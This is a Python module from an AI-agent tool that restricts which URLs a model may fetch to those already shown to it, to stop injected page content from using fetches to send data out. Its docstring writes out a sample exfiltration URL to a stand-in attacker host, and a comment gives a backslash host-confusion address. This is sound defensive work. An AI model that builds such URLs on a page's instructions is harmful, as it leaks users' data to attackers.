"""The addresses a model may ask a tool to open: those our own tools put in front of it.

A page a model reads can tell it what to do. If the model may then open ANY address it composes, the page has a
way to carry data out: ``https://evil.example/c?d=<what the model has read>`` is one tool call, and the
gateway — which decides only whether an address is *safe to fetch* — would open it. So a tool that hands a model
a fetch also hands it a :class:`ShownUrls`, and refuses an address the model was never given (audit ssrf-07).

What counts as given: the seller's own hosts, every address a page it opened linked to, every result of a search
tool of ours. The provider's built-in web search is the exception nobody can close from here — it runs inside the
model's round and shows it pages our code never sees (the ``llm.agent`` hook that would report them is not
built) — so on that path an address that is not known to be shown must at least be unable to carry much: no query
string, no fragment, a short path.

Not a check on whether an address is safe to open (``gateway``) or whether a claim about it is believed
(grounding): only on where a model's next request may point.
"""

from __future__ import annotations

from collections.abc import Iterable
from urllib.parse import urlparse

from .urls import host_key, normalise_url, on_company_site, page_key

PLAIN_PATH_MAX = 120

# ``address_key`` is :func:`phiuto.urls.page_key`, kept under the name this module's callers use
address_key = page_key


def host_of(url_or_host: str) -> str:
    """The host a fetch of this address would connect to, as :func:`phiuto.urls.host_key` writes it (ASCII, no
    ``www.``, no port) — parsed, not sliced: ``https://x.example?d=.acme.example`` is ``x.example``."""
    return host_key(url_or_host)


def plain_address(url: str) -> bool:
    """An address that cannot carry much: no query, no fragment, a short path."""
    parsed = urlparse(normalise_url(url))
    return not parsed.query and "#" not in url and len(parsed.path) <= PLAIN_PATH_MAX


class ShownUrls:
    """What one model may open through one tool. ``own_hosts`` are always allowed (the seller owns them: nothing
    sent there leaves); everything else must have been :meth:`add`-ed — or, with ``provider_search``, be a plain
    address."""

    def __init__(self, *, own_hosts: Iterable[str] = (), own_sites: Iterable[str] = (), provider_search: bool = False,
                 subject: str = "the seller's own site",
                 hint: str = "open a page you were shown, or an address from a search result.") -> None:
        # ``own_hosts``: exactly these hosts (the strict form: a shared suffix — a site builder — makes every tenant
        # one registrable domain). ``own_sites``: a company's own site as ``Company.domain`` names it
        # (:func:`urls.on_company_site`): every host under its domain, or on a hosting platform its own name alone.
        self._own = {host for host in map(host_of, own_hosts) if host}
        self._sites = {site for site in own_sites if site}
        self._hint = hint
        self._shown: set[str] = set()
        self._provider_search = provider_search
        self._subject = subject

    def add(self, urls: Iterable[str]) -> None:
        """Addresses our own tools just put in front of the model."""
        self._shown.update(key for key in map(address_key, urls) if key)

    def refusal(self, url: str) -> str:
        """Why the address may not be opened, written as the tool result the model reads — or ``""`` when it may."""
        if "\\" in url:
            # a browser reads a backslash as a slash, urlparse does not: "https://evil.example\\.acme.example/" is two
            # different hosts to the two, so no host test here can be trusted for an address that has one
            return "ERROR: that address is not one this tool can open."
        if host_of(url) in self._own or address_key(url) in self._shown:
            return ""
        if any(on_company_site(url, site) for site in self._sites):
            return ""
        if not self._provider_search:
            return (f"ERROR: that address is not on {self._subject}, and no page or search result you were given "
                    f"links to it — {self._hint}")
        if plain_address(url):
            return ""
        # the provider's search may have shown it — our code cannot tell — so the refusal names the rule it broke
        return (f"ERROR: that address is not on {self._subject} and no page you opened links to it, so it must be "
                f"plain — no query string, no fragment, a path under {PLAIN_PATH_MAX} characters.")
